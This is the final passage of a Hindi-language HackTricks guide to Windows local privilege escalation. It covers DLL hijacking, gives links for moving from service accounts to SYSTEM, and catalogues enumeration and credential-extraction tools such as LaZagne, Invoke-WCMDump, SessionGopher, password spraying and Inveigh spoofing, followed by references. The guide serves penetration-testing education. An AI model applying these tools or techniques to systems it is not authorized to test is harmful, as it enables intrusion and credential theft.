यदि आप [**नामित पाइप का उपयोग करके उच्च इंटिग्रिटी से System तक पहुँचने का उदाहरण पढ़ना चाहते हैं, तो इसे पढ़ें**](from-high-integrity-to-system-with-name-pipes.md)।

### <span class="translation-source-anchor" id="dll-hijacking"></span>DLL हाइजैकिंग

यदि आप **किसी DLL को हाइजैक** करने में सफल होते हैं, जिसे **प्रोसेस** **लोड** कर रहा है और जो **SYSTEM** के रूप में चल रहा है, तो आप उन अनुमतियों के साथ मनमाना कोड चला सकेंगे। इसलिए DLL हाइजैकिंग इस तरह के विशेषाधिकार-वृद्धि के लिए भी उपयोगी है। इसके अलावा, इसे **उच्च इंटिग्रिटी वाली प्रोसेस से करना कहीं अधिक आसान** है, क्योंकि उसे DLL लोड करने के लिए उपयोग किए जाने वाले फ़ोल्डरों पर **लिखने की अनुमति** होगी।\
**आप** [**DLL हाइजैकिंग के बारे में यहाँ और जान सकते हैं**](dll-hijacking/index.html)।

### <span class="translation-source-anchor" id="from-administrator-or-network-service-to-system"></span>**Administrator या Network Service से System तक**

- [https://github.com/sailay1996/RpcSsImpersonator](https://github.com/sailay1996/RpcSsImpersonator)
- [https://decoder.cloud/2020/05/04/from-network-service-to-system/](https://decoder.cloud/2020/05/04/from-network-service-to-system/)
- [https://github.com/decoder-it/NetworkServiceExploit](https://github.com/decoder-it/NetworkServiceExploit)

### <span class="translation-source-anchor" id="from-local-service-or-network-service-to-full-privs"></span>LOCAL SERVICE या NETWORK SERVICE से पूर्ण विशेषाधिकारों तक

**पढ़ें:** [**https://github.com/itm4n/FullPowers**](https://github.com/itm4n/FullPowers)

## <span class="translation-source-anchor" id="more-help"></span>और सहायता

[स्टैटिक इम्पैकेट बाइनरी](https://github.com/ropnop/impacket_static_binaries)

## <span class="translation-source-anchor" id="useful-tools"></span>उपयोगी टूल

**विंडोज़ पर स्थानीय विशेषाधिकार-वृद्धि के संभावित रास्ते खोजने का सबसे अच्छा टूल:** [**WinPEAS**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)

**PS**

[**PrivescCheck**](https://github.com/itm4n/PrivescCheck)\
[**PowerSploit-Privesc(PowerUP)**](https://github.com/PowerShellMafia/PowerSploit) **-- गलत कॉन्फ़िगरेशन और संवेदनशील फ़ाइलें जाँचें (**[**यहाँ देखें**](https://github.com/carlospolop/hacktricks/blob/master/windows/windows-local-privilege-escalation/broken-reference/README.md)**)। पता लगाया गया।**\
[**JAWS**](https://github.com/411Hall/JAWS) **-- कुछ संभावित गलत कॉन्फ़िगरेशन की जाँच करें और जानकारी इकट्ठा करें (**[**यहाँ जाँचें**](https://github.com/carlospolop/hacktricks/blob/master/windows/windows-local-privilege-escalation/broken-reference/README.md))।\
[**privesc** ](https://github.com/enjoiz/Privesc)**-- गलत कॉन्फ़िगरेशन जाँचें**\
[**SessionGopher**](https://github.com/Arvanaghi/SessionGopher) **-- PuTTY, WinSCP, SuperPuTTY, FileZilla और RDP के सहेजे गए सत्रों की जानकारी निकालता है। स्थानीय सिस्टम पर -Thorough का उपयोग करें।**\
[**Invoke-WCMDump**](https://github.com/peewpw/Invoke-WCMDump) **-- Credential Manager से क्रेडेंशियल निकालता है। पता लगाया गया।**\
[**DomainPasswordSpray**](https://github.com/dafthack/DomainPasswordSpray) **-- डोमेन में एकत्रित पासवर्ड स्प्रे करें**\
[**Inveigh**](https://github.com/Kevin-Robertson/Inveigh) **-- Inveigh एक PowerShell ADIDNS/LLMNR/mDNS स्पूफ़र और मैन-इन-द-मिडल टूल है।**\
[**WindowsEnum**](https://github.com/absolomb/WindowsEnum/blob/master/WindowsEnum.ps1) **-- Windows पर विशेषाधिकार-वृद्धि के लिए बुनियादी गणना**\
[~~**Sherlock**~~](https://github.com/rasta-mouse/Sherlock) **~~**~~ -- खोजें ज्ञात विशेषाधिकार-वृद्धि कमजोरियों के लिए (Watson के लिए अप्रचलित)\
[~~**WINspect**~~](https://github.com/A-mIn3/WINspect) -- स्थानीय जाँचें **(एडमिन अधिकार आवश्यक)**

**एक्ज़ीक्यूटेबल**

[**Watson**](https://github.com/rasta-mouse/Watson) -- ज्ञात विशेषाधिकार-वृद्धि कमजोरियों को खोजता है (VisualStudio का उपयोग करके संकलित करना होगा) ([**पहले से संकलित**](https://github.com/carlospolop/winPE/tree/master/binaries/watson))\
[**SeatBelt**](https://github.com/GhostPack/Seatbelt) -- गलत कॉन्फ़िगरेशन खोजने के लिए होस्ट की जाँच करता है (विशेषाधिकार बढ़ाने वाले टूल से ज़्यादा जानकारी इकट्ठा करने का टूल) (इसे कंपाइल करना ज़रूरी है) ([**पहले से कंपाइल किया हुआ**](https://github.com/carlospolop/winPE/tree/master/binaries/seatbelt))\
[**LaZagne**](https://github.com/AlessandroZ/LaZagne) **-- कई सॉफ़्टवेयर से क्रेडेंशियल निकालता है (GitHub पर पहले से संकलित exe)**\
[**SharpUP**](https://github.com/GhostPack/SharpUp) **-- PowerUp का C# पोर्ट**\
[~~**Beroot**~~](https://github.com/AlessandroZ/BeRoot) **~~**~~ -- गलत कॉन्फ़िगरेशन की जाँच करें (GitHub पर पहले से संकलित executable)। Win10 में यह ठीक से काम नहीं करता। इसकी अनुशंसा नहीं की जाती।\
[~~**Windows-Privesc-Check**~~](https://github.com/pentestmonkey/windows-privesc-check) -- संभावित गलत कॉन्फ़िगरेशन की जाँच करें (Python से exe)। इसकी अनुशंसा नहीं की जाती। Win10 में यह ठीक से काम नहीं करता।

**बैच फ़ाइल**

[**winPEASbat** ](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS)-- इस पोस्ट के आधार पर बनाया गया टूल (इसे ठीक से काम करने के लिए accesschk की आवश्यकता नहीं है, लेकिन यह उसका उपयोग कर सकता है)।

**स्थानीय**

[**Windows-Exploit-Suggester**](https://github.com/GDSSecurity/Windows-Exploit-Suggester) -- **systeminfo** का आउटपुट पढ़ता है और काम करने वाले एक्सप्लॉइट सुझाता है (स्थानीय Python)\
[**Windows Exploit Suggester Next Generation**](https://github.com/bitsadmin/wesng) -- **systeminfo** का आउटपुट पढ़ता है और काम करने वाले एक्सप्लॉइट सुझाता है (स्थानीय Python)

**Meterpreter**

_multi/recon/local_exploit_suggestor_

आपको .NET के सही संस्करण का उपयोग करके प्रोजेक्ट संकलित करना होगा ([यह देखें](https://rastamouse.me/2018/09/a-lesson-in-.net-framework-versions/))। पीड़ित होस्ट पर .NET का इंस्टॉल किया गया संस्करण देखने के लिए आप यह कर सकते हैं:

```
C:\Windows\microsoft.net\framework\v4.0.30319\MSBuild.exe -version #Compile the code with the version given in "Build Engine version" line
```





## <span class="translation-source-anchor" id="references"></span>संदर्भ

- [1] [Windows में विशेषाधिकार-वृद्धि की बुनियादी बातें](http://www.fuzzysecurity.com/tutorials/16.html)
- [2] [कमज़ोर फ़ोल्डर अनुमतियों का फ़ायदा उठाकर विशेषाधिकार बढ़ाना](http://www.greyhathacker.net/?p=738)
- [3] [Windows में विशेषाधिकार-वृद्धि - एक चीटशीट](http://it-ovid.blogspot.com/2012/02/windows-privilege-escalation.html)
- [4] [lpeworkshop - Windows / Linux स्थानीय विशेषाधिकार वृद्धि कार्यशाला](https://github.com/sagishahar/lpeworkshop)
- [5] [DerbyCon 3.0 - Windows हमले: AT नया ब्लैक है (Rob Fuller और Chris Gates)](https://www.youtube.com/watch?v=_8xJaaQlpBo)
- [6] [विशेषाधिकार वृद्धि - Windows - संपूर्ण OSCP मार्गदर्शिका](https://sushant747.gitbooks.io/total-oscp-guide/privilege_escalation_windows.html)
- [7] [Windows - विशेषाधिकार वृद्धि - PayloadsAllTheThings](https://github.com/swisskyrepo/PayloadsAllTheThings/blob/master/Methodology%20and%20Resources/Windows%20-%20Privilege%20Escalation.md)
- [8] [Windows विशेषाधिकार वृद्धि मार्गदर्शिका](https://www.absolomb.com/2018-01-26-Windows-Privilege-Escalation-Guide/)
- [9] [Windows-विशेषाधिकार-वृद्धि चेकलिस्ट](https://github.com/netbiosX/Checklists/blob/master/Windows-Privilege-Escalation.md)
- [10] [Windows-विशेषाधिकार-वृद्धि](https://github.com/frizb/Windows-Privilege-Escalation)
- [11] [पेनटेस्टरों के लिए Windows विशेषाधिकार वृद्धि के तरीके](https://pentest.blog/windows-privilege-escalation-methods-for-pentesters/)
- [12] [0xdf – HTB/VulnLab JobTwo: SMTP के ज़रिए Word VBA मैक्रो फ़िशिंग → hMailServer क्रेडेंशियल डिक्रिप्शन → SYSTEM तक पहुँचने के लिए Veeam CVE-2023-27532](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [13] [HTB Reaper: फ़ॉर्मैट-स्ट्रिंग लीक + स्टैक BOF → VirtualAlloc ROP (RCE) और कर्नेल टोकन की चोरी](https://0xdf.gitlab.io/2025/08/26/htb-reaper.html)
- [14] [Check Point Research – सिल्वर फ़ॉक्स का पीछा: कर्नेल की छायाओं में बिल्ली और चूहे का खेल](https://research.checkpoint.com/2025/silver-fox-apt-vulnerable-drivers/)
- [15] [Unit 42 – SCADA सिस्टम में मौजूद विशेषाधिकार-प्राप्त फ़ाइल सिस्टम की भेद्यता](https://unit42.paloaltonetworks.com/iconics-suite-cve-2025-0921/)
- [16] [सिम्बॉलिक लिंक परीक्षण उपकरण – CreateSymlink का उपयोग](https://github.com/googleprojectzero/symboliclink-testing-tools/blob/main/CreateSymlink/CreateSymlink_readme.txt)
- [17] [अतीत की एक कड़ी। Windows पर सिम्बॉलिक लिंक का दुरुपयोग](https://infocon.org/cons/SyScan/SyScan%202015%20Singapore/SyScan%202015%20Singapore%20presentations/SyScan15%20James%20Forshaw%20-%20A%20Link%20to%20the%20Past.pdf)
- [18] [RIP RegPwn – MDSec](https://www.mdsec.co.uk/2026/03/rip-regpwn/)
- [19] [RegPwn BOF (Cobalt Strike BOF पोर्ट)](https://github.com/Flangvik/RegPwnBOF)
- [20] [ZDI - Node.js के भरोसे की चूक: Windows पर ख़तरनाक मॉड्यूल रिज़ॉल्यूशन](https://www.thezdi.com/blog/2026/4/8/nodejs-trust-falls-dangerous-module-resolution-on-windows)
- [21] [Node.js मॉड्यूल: `node_modules` फ़ोल्डरों से लोड करना](https://nodejs.org/api/modules.html#loading-from-node_modules-folders)
- [22] [npm package.json: `optionalDependencies`](https://docs.npmjs.com/cli/v11/configuring-npm/package-json#optionaldependencies)
- [23] [प्रोसेस मॉनिटर (Procmon)](https://learn.microsoft.com/en-us/sysinternals/downloads/procmon)
- [24] [Trail of Bits - C/C++ चेकलिस्ट की चुनौतियाँ, हल सहित](https://blog.trailofbits.com/2026/05/05/c/c-checklist-challenges-solved/)
- [25] [Microsoft Learn - RtlQueryRegistryValues फ़ंक्शन](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-rtlqueryregistryvalues)
- [26] [PowerShell Gallery - NtObjectManager](https://www.powershellgallery.com/packages/NtObjectManager/2.0.1)
- [27] [सुरक्षा-ज़ोन - CVE-2026-36213](https://github.com/sec-zone/CVE-2026-36213)
- [28] [sec-zone - सेवा बाइनरी का अपहरण](https://github.com/sec-zone/Hijack-service-binaries)
- [29] [Pwn2Own में Microslop: Windows LPE के लिए CLDFLT और DirectX कर्नेल रेस कंडीशन्स को चेन करना](https://dungnm.hashnode.dev/pwn2own-with-microslop)
- [30] [सब पर राज करने के लिए एक I/O Ring: Windows 11 पर पूर्ण रीड/राइट एक्सप्लॉइट प्रिमिटिव](https://windows-internals.com/one-i-o-ring-to-rule-them-all-a-full-read-write-exploit-primitive-on-windows-11/)
- [31] [मनमाने फ़ाइल डिलीट का दुरुपयोग करके विशेषाधिकार बढ़ाना और अन्य शानदार तरकीबें](https://www.zerodayinitiative.com/blog/2022/3/16/abusing-arbitrary-file-deletes-to-escalate-privilege-and-other-great-tricks)
- [32] [thezdi/PoC - FilesystemEoPs एक्सप्लॉइट कोड](https://github.com/thezdi/PoC/tree/main/FilesystemEoPs)
- [33] [GoSecure – WSUS हमले भाग 2: CVE-2020-1013, Windows 10 का लोकल प्रिविलेज एस्केलेशन 1-Day](https://www.gosecure.net/blog/2020/09/08/wsus-attacks-part-2-cve-2020-1013-a-windows-10-local-privilege-escalation-1-day/)
- [34] [Windows 7: Credential Manager और Windows Vault की पड़ताल](https://www.neowin.net/news/windows-7-exploring-credential-manager-and-windows-vault)
- [35] [jas502n - CVE-2019-1388 PoC](https://github.com/jas502n/CVE-2019-1388)
- [36] [research.nccgroup.com - Kerberos रिसोर्स-बेस्ड कंस्ट्रेन्ड डेलिगेशन: जब इमेज में बदलाव से प्रिविलेज एस्केलेशन होता है](https://research.nccgroup.com/2019/08/20/kerberos-resource-based-constrained-delegation-when-an-image-change-leads-to-a-privilege-escalation)
- [37] [blog.ropnop.com - Windows 10 Ssh Agent से Ssh निजी कुंजियाँ निकालना](https://blog.ropnop.com/extracting-ssh-private-keys-from-windows-10-ssh-agent)
- [38] [SpecterOps – एंटरप्राइज़ अपडेट सर्वरों को बैकडोर फ़ैक्टरियों में बदलना (0_o) – भाग 1](https://specterops.io/blog/2026/08/05/turning-enterprise-update-servers-into-backdoor-factories-part-1/)
- [39] [SpecterOps – एंटरप्राइज़ अपडेट सर्वरों को बैकडोर फ़ैक्टरियों में बदलना (0_o) – भाग 2](https://specterops.io/blog/2026/08/05/turning-enterprise-update-servers-into-backdoor-factories-part-2/)
- [40] [bagelByt3s – NotWSUSPicious](https://github.com/bagelByt3s/NotWSUSPicious)
- [41] [Exodus Intelligence - Microsoft Windows Installer फ़ोल्डर डिलीट प्रिविलेज एस्केलेशन](https://blog.exodusintel.com/2026/07/06/microsoft-windows-installer-folder-delete-privilege-escalation/)
- [42] [माइक्रोसॉफ्ट सुरक्षा प्रतिक्रिया केंद्र - CVE-2025-27727](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-27727)
- [43] [MDSec - Total Recall: NT तक अपने कदमों के निशान फिर से खोजना AUTHORITY\SYSTEM](https://www.mdsec.co.uk/2026/02/total-recall-retracing-your-steps-back-to-nt-authoritysystem/)
- [44] [NCC Group - Windows MIDI Services साझा-मेमोरी ऑफ़सेट विशेषाधिकार वृद्धि संबंधी परामर्श](https://nccgroup.com/research/technical-advisory-microsoft-windows-midi-service-module-escalation-of-privileges-cve-2026-62688)
- [45] [HTB: Eloquia - लॉक की गई .NET सेवा निष्पादन योग्य फ़ाइल को बदलना](https://0xdf.gitlab.io/2026/10/17/htb-eloquia.html)
{{#include ../../banners/hacktricks-training.md}}
